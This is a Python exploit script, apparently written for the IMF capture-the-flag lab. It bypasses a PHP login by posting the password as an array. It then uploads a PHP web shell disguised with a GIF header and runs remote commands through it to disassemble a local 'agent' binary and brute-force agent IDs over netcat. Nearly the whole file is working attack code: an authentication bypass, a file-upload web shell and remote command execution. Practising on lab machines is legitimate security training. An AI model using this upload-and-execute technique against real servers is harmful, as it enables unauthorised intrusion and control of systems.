#!/usr/bin/env python3
"""IMF CTF - Agent binary analysis and exploitation"""
import requests, re

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

gif_header = b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;'
r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
    files={'file': ('cmd.gif', gif_header + b'<?=`$_GET[1]`?>', 'image/gif')})
m = re.search(r'<!--\s*([a-f0-9]+)\s*-->', r.text)
shell_url = f'http://192.168.1.113/imfadministrator/uploads/{m.group(1)}.gif'

def cmd(command):
    r = s.get(shell_url, params={'1': command})
    content = r.content
    gif_end = content.find(b'\x00;')
    if gif_end != -1:
        return content[gif_end+2:].decode('utf-8', errors='replace').strip()
    return content[len(gif_header):].decode('utf-8', errors='replace').strip()

# More thorough strings analysis to find the Agent ID
print("=== Agent strings (all) ===")
print(cmd('strings /usr/local/bin/agent'))

# Disassemble and look for comparison instructions
print("\n=== objdump key sections ===")
# Find the comparison against the Agent ID
print(cmd('objdump -d /usr/local/bin/agent | grep -A2 "cmp\\|strncmp" | head -40'))

# Check if ltrace is available
print("\n=== ltrace test ===")
print(cmd('which ltrace'))

# Try to find the hardcoded ID value in the binary
print("\n=== Hex dump for numbers ===")
print(cmd('xxd /usr/local/bin/agent | grep -i "4809\\|agent"'))

# Try common agent IDs
print("\n=== Testing Agent IDs ===")
for agent_id in ['48093572', '1234', '0000', 'admin', '7482', '8279', '9467', '482796']:
    result = cmd(f'echo "{agent_id}" | nc -w 1 127.0.0.1 7788')
    validated = 'Validated' in result or 'Menu' in result
    print(f"  ID '{agent_id}': validated={validated}")
    if validated:
        print(f"    >>> {result}")

# Binary analysis - check for hardcoded integers in the comparison
print("\n=== Looking for cmp instructions with immediates ===")
print(cmd('objdump -d /usr/local/bin/agent | grep -B2 "Invalid Agent" | head -20'))

# Get the main function disassembly
print("\n=== Main function ===")
print(cmd('objdump -d /usr/local/bin/agent | sed -n "/<main>/,/^$/p" | head -80'))
